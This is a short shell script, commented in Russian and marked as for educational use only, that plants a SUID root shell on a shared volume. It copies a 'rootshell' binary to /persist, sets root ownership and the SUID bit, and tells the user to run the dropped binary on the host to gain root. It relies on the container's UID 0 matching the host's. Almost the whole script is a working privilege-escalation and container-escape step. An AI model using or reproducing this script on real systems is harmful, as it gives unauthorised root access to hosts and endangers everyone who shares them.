#!/bin/sh
# root.sh — раскладывает SUID-шелл на общий том.
# ⚠️ ТОЛЬКО ДЛЯ УЧЕБНЫХ ЦЕЛЕЙ.
set -eu

echo "[*] copying rootshell to shared volume (/persist)..."
cp /rootshell /persist/rootshell

echo "[*] setting owner root:root + SUID bit..."
chown 0:0 /persist/rootshell        # владелец root (в дефолте UID 0 контейнера = UID 0 хоста)
chmod 4755 /persist/rootshell       # 4000 = SUID, 755 = rwxr-xr-x

echo "[*] done. On the host run the dropped binary to get root:"
ls -la /persist/rootshell
